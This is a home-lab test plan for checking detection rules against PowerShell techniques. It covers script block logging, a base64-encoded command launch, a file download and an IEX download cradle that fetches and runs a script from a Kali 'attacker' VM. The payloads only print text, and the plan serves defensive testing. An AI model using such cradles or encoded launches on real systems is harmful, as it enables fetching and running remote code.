# D3 test plan

All commands are harmless: they print text or download a text file from my own Kali VM.

## Pre-check
- [ ] Script block logging enabled (`gpedit.msc` → Administrative Templates → Windows Components → Windows PowerShell → Turn on PowerShell Script Block Logging)
- [ ] `Get-WinEvent -LogName Microsoft-Windows-PowerShell/Operational -MaxEvents 3` shows 4104 events

## 1. Encoded command from a non-PowerShell parent (100120)
In **cmd.exe** on win-endpoint:
```cmd
powershell -NoProfile -Command "[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output D3-encoded-test'))"
:: copy the output, then:
powershell -NoProfile -enc <paste-base64-here>
```
Expected: 100120, with parent `cmd.exe`.

## 2. Download only (100121)
On kali-attacker, serve a harmless file:
```bash
mkdir -p ~/d3 && echo 'Write-Output "D3 cradle test"' > ~/d3/hello.ps1
cd ~/d3 && python3 -m http.server 8000
```
On win-endpoint (PowerShell):
```powershell
Invoke-WebRequest http://10.10.10.50:8000/hello.ps1 -OutFile $env:TEMP\hello.ps1 -UseBasicParsing
```
Expected: 100121.

## 3. Download cradle (100122)
```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.50:8000/hello.ps1')
```
Expected: 100122 (level 12). Microsoft Defender may also flag this pattern, because cradles are a known technique even when the content is harmless. If it does, record that in the notes; it's a second detection layer.

## Cleanup
```powershell
Remove-Item $env:TEMP\hello.ps1
```

## Evidence to save
- [ ] Alerts 100120 / 100121 / 100122 in the dashboard → `screenshots/D3-*.png`
- [ ] The raw 4104 event showing the decoded script text
- [ ] Defender's reaction, if any
